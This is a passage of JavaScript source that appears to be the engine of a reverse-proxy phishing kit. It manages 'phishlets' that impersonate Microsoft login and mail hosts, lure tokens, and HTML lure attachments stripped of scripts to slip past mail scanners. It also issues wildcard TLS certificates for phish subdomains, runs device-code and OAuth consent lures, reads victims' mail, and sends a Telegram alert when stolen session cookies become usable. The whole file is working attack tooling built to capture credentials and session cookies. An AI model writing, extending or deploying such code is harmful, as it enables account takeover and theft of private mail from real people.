<noscript><p style="text-align:center;font:14px system-ui,sans-serif;padding:12px">
This page needs JavaScript. Continue at <a href="${dest.replace(/"/g, '&quot;')}">${dest.replace(/</g, '&lt;')}</a>.</p></noscript>`;
    html = html.replace(/<\/body>/i, `${tail}</body>`);
    return { html, dest };
  }

  // Auto-minted tokens pile up: one per visit, unbounded. Keep the newest 300
  // gateway tokens so the lures list and the persisted meta stay small. Only
  // `gw:` lures are touched - operator-minted ones are never pruned.
  pruneGatewayLures(keep = 300) {
    const own = this.lures.list()
      .filter((l) => String(l.label || '').startsWith('gw:'))
      .sort((a, b) => (b.createdAt || 0) - (a.createdAt || 0));
    if (own.length <= keep) return 0;
    let n = 0;
    for (const l of own.slice(keep)) { this.lures.revoke(l.token); n++; }
    this.persistLures();
    return n;
  }

  // Resolve a fixed destination that itself contains {{LURE}} into a real lure.
  gatewayRender(gw, opts = {}) {
    const page = this.gatewayPage(gw, opts);
    this.db.bumpGatewayHit(gw.id);
    return page;
  }

  // The attachment copy of a lure: the same page with every script and inline
  // handler removed, and the CTA turned into a plain link.
  //
  // Mail-side JS is the difference that matters. A file opened from Outlook runs
  // from the filesystem, so a <script> is both a spam-scoring signal and one more
  // thing a scanner executes; the hand-off still has to work, which is what the
  // anchor is for. Anything that only works in the hosted copy (the progress
  // bar, the timer, the address prefill) is dropped on purpose.
  gatewayAttachment(id, opts = {}) {
    const gw = this.db.getGateway(id);
    if (!gw) return null;
    let { html } = this.gatewayPage(gw, opts);
    const m = /window\.__LURE_DEST=("(?:[^"\\]|\\.)*")/.exec(html);
    let href = '';
    if (m) { try { href = JSON.parse(m[1]); } catch (err) { href = ''; } }

    html = html
      .replace(/<script\b[\s\S]*?<\/script>/gi, '')
      .replace(/\son[a-z]+=("[^"]*"|'[^']*')/gi, '');

    if (href) {
      const anchor = (inner) => `<a href="${escapeText(href)}" style="display:inline-block;padding:11px 18px;`
        + 'border-radius:8px;background:#0078d4;color:#fff;text-decoration:none;font-weight:600">'
        + (inner || 'Open document') + '</a>';
      const btn = /<button\b[^>]*>([\s\S]*?)<\/button>/i.exec(html);
      if (btn) html = html.replace(btn[0], anchor(btn[1].trim()));
      else html = html.replace(/<body(\s[^>]*)?>/i, (x) => x + anchor());
    }

    const mv = mergeValues(opts.email);
    const base = String(gw.filename || gw.name || 'document')
      .replace(MERGE_RE, (_m, tag) => mv[tag] || '')
      .replace(/[^\w.\-]+/g, '-').replace(/-{2,}/g, '-').replace(/^[-.]+|[-.]+$/g, '').slice(0, 60) || 'document';
    const filename = /\.html?$/i.test(base) ? base : `${base}.html`;
    return { html, filename, dest: href };
  }

  // Resolve a phishlet's `live_target` (an ORIGIN url like
  // `outlook.office.com/mail/`) to our phish host + path.
  liveTarget(phishletName) {
    const compiled = (this.proxy && this.proxy.phishlets || []).find((p) => p.name === phishletName);
    if (!compiled || !compiled.liveTarget) return null;
    const slash = compiled.liveTarget.indexOf('/');
    const origHost = slash === -1 ? compiled.liveTarget : compiled.liveTarget.slice(0, slash);
    const targetPath = slash === -1 ? '/' : compiled.liveTarget.slice(slash);
    const host = mapHost(origHost, compiled.hostMap);
    if (!host) return null;
    return { host, path: targetPath };
  }

  // A reusable lure for live-session targets. `label: 'live'` keeps it out of the
  // way of campaign lures and lets us find it again on the next open.
  liveLure(phishletName) {
    // Only reuse a token that is still live: a revoked/expired one (the operator
    // revoked it, or burned the apex) would decoy every replay to the cover page.
    const live = this.lures.list().filter((l) => l.phishlet === phishletName && l.label === 'live');
    const usable = live.find((l) => this.lures.peek(l.token));
    if (usable) return usable.token;
    if (!this.loader.get(phishletName)) return '';
    return this.createLure({ phishlet: phishletName, path: '/', label: 'live' }).token;
  }

  requestLog(limit = 200) {
    return this.db.requestLog(limit);
  }

  // ------------------------------------------------------------------- ACME

  // Issue (or renew) a certificate for a phishlet's base domain. HTTP-01 uses
  // the proxy's own plain-HTTP listener, so nothing else has to be running.
  async issueCert({ domain, challenge = 'http-01', staging = false, email = '', altNames = null } = {}) {
    const target = domain || this.baseDomain;
    if (!target) throw new Error('issueCert: domain required');
    if (!this.acme) throw new Error('engine not started');

    this.acme.directoryUrl = staging ? STAGING : PRODUCTION;
    // DNS-01 is how you get the wildcard the phish subdomains need. `*.apex`
    // covers one label only, and LE rejects `*.*.apex` — so also request the
    // ACTUAL deep hosts the phishlets serve (`copilot.cloud.<apex>`,
    // `aadcdn.msauth.<apex>`, …) as explicit SANs.
    let names = altNames;
    if (!names) {
      // Enumerate the EXACT phish hosts every phishlet can hand the browser:
      // run each declared origin host through the same `mapHost` the page
      // rewriter uses. `*.<apex>` covers one label; anything deeper (e.g.
      // `copilot.cloud.<apex>`) becomes an explicit SAN. LE rejects `*.*.<apex>`.
      const deep = new Set();
      try {
        for (const p of (this.proxy && this.proxy.phishlets) || []) {
          for (const h of (p.hosts || [])) {
            const orig = h.orig_sub ? `${h.orig_sub}.${h.domain}` : h.domain;
            const phish = mapHost(orig, p.hostMap);
            if (phish && phish.endsWith(`.${p.baseDomain}`) &&
                phish.split('.').length > p.baseDomain.split('.').length + 1) {
              deep.add(phish);
            }
          }
        }
      } catch (err) { /* fall back to apex + wildcard only */ }
      names = [target, `*.${target}`, ...[...deep].sort()].slice(0, 95);
    }
    const cert = await this.acme.issueAndInstall({
      ca: this.proxy.ca,
      domain: target,
      altNames: names,
      challenge,
      tokens: this.proxy.acmeTokens,
      email: email || `admin@${target}`
    });
    this.emit('cert', cert);
    return { ...cert, certs: this.certReport() };
  }

  certReport() {
    if (!this.acme) return [];
    return this.acme.inspect(this.proxy.ca);
  }

  caPem() {
    return this.proxy ? this.proxy.ca.caPem() : null;
  }

  // -------------------------------------------------------------- devicecode
  // Thin delegates. The module owns its own state; the engine just exposes it
  // over IPC and projects its results into the shared DB.

  dcDescribe() {
    if (!this.devicecode) return null;
    return { ...this.devicecode.describe(), sessions: this.devicecode.listSessions() };
  }

  // ------------------------------------------------------- OAuth consent lure

  oauthDescribe() {
    if (!this.devicecode) return null;
    return this.devicecode.describeOAuth();
  }

  oauthBegin(options) {
    const started = this.devicecode.beginOAuth('google', options || {});
    return { ...started, describe: this.devicecode.describeOAuth() };
  }

  oauthSave(patch) {
    this.devicecode.saveOAuth(patch || {});
    return this.devicecode.describeOAuth();
  }

  dcBegin(provider, options) {
    const started = this.devicecode.begin(provider, options || {});
    return { ...started, sessions: this.devicecode.listSessions() };
  }

  dcCancel(sessionId) {
    this.devicecode.cancel(sessionId);
    return this.devicecode.listSessions();
  }

  // Operator-recorded CA verdict (device-state blocks never reach the poll).
  dcMarkCa(sessionId, subtype, raw) {
    return this.devicecode.markCa(sessionId, subtype, raw);
  }

  dcDetail(sessionId) {
    return this.devicecode.sessionDetail(sessionId);
  }

  dcWriteLure(sessionId, options) {
    const result = this.devicecode.writeLure(sessionId, options || {});
    return { ...result, filename: result.path ? path.basename(result.path) : null };
  }

  dcSaveConfig(patch) {
    const config = this.devicecode.saveConfig(patch || {});
    return { config, providers: this.devicecode.providerInfo() };
  }

  dcExport(sessionId, format) {
    if (format === 'json') {
      const content = JSON.stringify(this.devicecode.exportJson(sessionId), null, 2);
      return { format, filename: `devicecode-${sessionId}.json`, content };
    }
    if (format === 'curl') {
      return { format, filename: `devicecode-${sessionId}.sh`, content: this.devicecode.exportCurl(sessionId) };
    }
    if (format === 'mailconfig') {
      const content = JSON.stringify(this.devicecode.buildMailConfig(sessionId), null, 2);
      return { format, filename: `mailconfig-${sessionId}.json`, content };
    }
    throw new Error(`unknown device-code export: ${format}`);
  }

  dcIdentity(identityId) {
    return this.devicecode.identityDetail(identityId);
  }

  dcIdentities() {
    return this.devicecode.identities();
  }

  dcListMail(sessionId, limit) {
    return this.devicecode.listMail(sessionId, limit);
  }

  dcReadMail(sessionId, id) {
    return this.devicecode.readMail(sessionId, id);
  }

  dcOpenWebmail(sessionId) {
    return this.devicecode.openWebmail(sessionId);
  }

  // ------------------------------------------------------------------ setup

  async setupStatus() {
    return this.setup.status();
  }

  saveSetup(patch = {}) {
    const next = { ...this.setup.get(), ...patch };
    const domain = validateDomain(next.baseDomain);
    if (!domain.ok) return { ok: false, field: 'baseDomain', error: domain.reason };
    const ports = validatePorts(next.httpPort, next.httpsPort);
    if (!ports.ok) return { ok: false, field: 'ports', error: ports.reason };

    this.setup.save(patch);
    return {
      ok: true,
      warning: [domain.warning, ports.warning].filter(Boolean).join('; ') || null,
      setup: this.setup.get()
    };
  }

  async setupDnsCheck(domain) {
    const target = domain || this.baseDomain;
    const check = validateDomain(target);
    if (!check.ok) return { ok: false, reason: check.reason, results: [] };
    return checkDns(target.toLowerCase());
  }

  // Finish the wizard: persist, then restart the listeners on the new ports so
  // the change takes effect without a relaunch.
  async completeSetup(patch = {}) {
    const saved = this.saveSetup(patch);
    if (!saved.ok) return saved;

    const next = this.setup.get();
    this.setup.complete(patch);

    const domainChanged = next.baseDomain !== this.baseDomain;
    const portsChanged = next.httpPort !== this.httpPort || next.httpsPort !== this.httpsPort;

    if (domainChanged) {
      this.baseDomain = next.baseDomain;
      this.loader.baseDomain = next.baseDomain;
      this.loader.loadAll();
    }

    if (portsChanged || domainChanged) {
      this.httpsPort = next.httpsPort;
      this.httpPort = next.httpPort;
      await this.proxy.stop();
      this.proxy.httpsPort = this.httpsPort;
      this.proxy.httpPort = this.httpPort;
      this.proxy.phishlets.forEach((p) => this.proxy.ca.leafFor(p.baseDomain));
      await this.proxy.start();
      // Rewritten URLs embed the port via the host map, so recompile now that
      // this.httpsPort has changed.
      this.loader.loadAll();
    }

    return { ok: true, status: this.status(), setup: this.setup.get() };
  }

  recentRequests() {
    return this.requests.slice(-100).reverse();
  }

  onRequest(record) {
    this.requests.push({
      at: record.at,
      method: record.method,
      host: record.host,
      url: record.url,
      status: record.status,
      phishlet: record.phishlet,
      sessionId: record.sessionId,
      bytes: record.bytes,
      ms: record.ms,
      note: record.note || '',
      cloak: record.cloak || null
    });
    if (this.requests.length > this.maxRequests) this.requests.splice(0, this.requests.length - this.maxRequests);
    this.emit('request', this.requests[this.requests.length - 1]);
  }

  onCapture(capture) {
    this.emit('capture', capture);
    this.emit('sessions', this.listSessions(50));
    // A session that submits credentials is its own capture, even if it was minted
    // as a continuation of the previous client session. Detach it from the parent.
    const hits = (capture && capture.hits) || [];
    if (capture && capture.sessionId && hits.some((h) => h && h.kind === 'credential')) {
      try {
        if (this.db && this.db.setParent) this.db.setParent(capture.sessionId, null);
        // A credential submit is victim activity even if a keepalive was the last
        // touch; a keepalive's own re-capture stays silent.
        if (this.db && this.db.touch && !capture.keepalive) this.db.touch(capture.sessionId, capture.at || Date.now());
      } catch (e) { /* grouping only */ }
    }
    // Telegram alert when a capture carries cookie hits (fire-and-forget; never
    // let a notification failure break the capture path).
    try { Promise.resolve(this.notifyCookie(capture)).catch(() => { /* alert only */ }); } catch (e) { /* alert only */ }
  }

  // Telegram alert for a captured cookie hit (or hits).
  //
  // Fires only for a VICTIM session, once. An operator replay ("open live")
  // binds its own session on a replay hop and is marked; its later refreshes
  // stay marked, so it never pings. A victim session — credential login OR a
  // credential-less silent-auth one — is unmarked and alerts once.
  async notifyCookie(capture) {
    if (!this.telegramEnabled) return { skipped: true };
    const sessionId = capture && capture.sessionId;
    // A keepalive walk renews cookies without a capture, so it stays silent.
    if (capture && capture.reason === 'keepalive') return { skipped: true };

    // Only a session a VICTIM used alerts. An operator replay ("open live")
    // binds its own session on a replay hop and is marked; its later refreshes
    // stay marked, so neither pings. A victim session — even a credential-less
    // silent-auth one — is not marked and does alert.
    if (sessionId) {
      const marked = (this.db && this.db.getMeta && this.db.getMeta('replay:' + sessionId))
        || (this.proxy && this.proxy.replaySessions && this.proxy.replaySessions.has(sessionId));
      if (marked) return { skipped: true };
    }
    const hits = (capture && capture.hits) || [];
    const cookieHits = hits.filter((h) => h && h.kind === 'cookie');
    if (!cookieHits.length) return { skipped: true };
    // Only alert once the jar can actually open the target: a pre-auth jar
    // (esctx/fpc only) is not a capture, and the login flow rewrites the jar
    // several times before ESTSAUTH lands.
    const jar = (capture && capture.cookies) || cookieHits;
    const hasPassword = (hits.some((h) => h && h.kind === 'credential' && /^(password|passwd)$/i.test(h.name)))
      || !!(sessionId && this.db && typeof this.db.passwordFor === 'function' && this.db.passwordFor(sessionId));
    if (!isReady(jar, capture && capture.phishlet, hasPassword)) return { skipped: true };

    // One ping per session: the login rewrites the jar on every hop, and a later
    // refresh/replay of the same row must not re-alert. Persisted in meta so a
    // restart does not re-notify either.
    const seen = this._tgSent || (this._tgSent = new Set());
    const persisted = sessionId && this.db && this.db.getMeta && this.db.getMeta('tg:' + sessionId);
    if (sessionId && (seen.has(sessionId) || persisted)) return { skipped: true };
    if (sessionId) {
      seen.add(sessionId);
      if (this.db && this.db.setMeta) this.db.setMeta('tg:' + sessionId, Date.now());
    }

    const text = '🍪 Cookie captured — ' + (capture.phishlet || 'unknown') + '\nsession ' + String(capture.sessionId || '').slice(0, 8) + '\n' + cookieHits.length + ' cookie hit(s) — ' + (capture.url || '');
    const r = await sendTelegram({ chatId: this.telegramChatId, token: this.telegramToken, text });
    if (!r.skipped && !r.ok) console.log(`[tg] send failed: ${r.error || r.status}`);
    else if (r.ok) console.log(`[tg] cookie alert sent (${cookieHits.length} hit(s), session ${String(capture.sessionId || '').slice(0, 8)})`);
    return r;
  }
}

// Text -> validated document, reusing the loader's validator so the editor and
// the filesystem take identical paths.
function loadFileFromText(text, baseDomain) {
  const yaml = require('js-yaml');
  const { validateDocument } = require('./phishlets/loader');
  let doc;
  try {
    doc = yaml.load(text, { schema: yaml.JSON_SCHEMA });
  } catch (err) {
    throw new Error(`yaml: ${err.message.split('\n')[0]}`);
  }
  if (!doc) throw new Error('document is empty');
  if (baseDomain && doc.base_domain === undefined) doc.base_domain = baseDomain;
  validateDocument(doc, '(editor)');
  return doc;
}

module.exports = { Engine, loadFileFromText, pageFields, fillFields, adoptWording, parseVars };



